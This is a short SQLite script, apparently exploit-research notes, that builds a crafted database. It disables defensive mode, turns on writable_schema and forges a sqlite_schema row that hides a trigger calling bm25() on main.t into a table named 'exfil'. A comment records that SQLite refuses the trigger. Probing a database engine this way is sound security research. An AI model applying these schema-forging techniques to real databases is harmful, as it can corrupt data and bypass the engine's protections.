-- Add to the crafted DB (doc355.db): table src + table exfil + forged type='index'
-- row holding a trigger that tries to call bm25() on main.t during the VACUUM copy
-- (agents/dml-triggers style).  Measured result: the trigger is refused
-- ("trigger trsrc cannot reference objects in database main").
.dbconfig defensive off
CREATE TABLE src(x);
INSERT INTO src VALUES(1);
CREATE TABLE exfil(a, b);
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql)
 VALUES('index','trsrc','src',0,
  'CREATE TRIGGER trsrc AFTER INSERT ON src BEGIN INSERT INTO exfil SELECT -1, bm25(t) FROM main.t(''abc''); END');
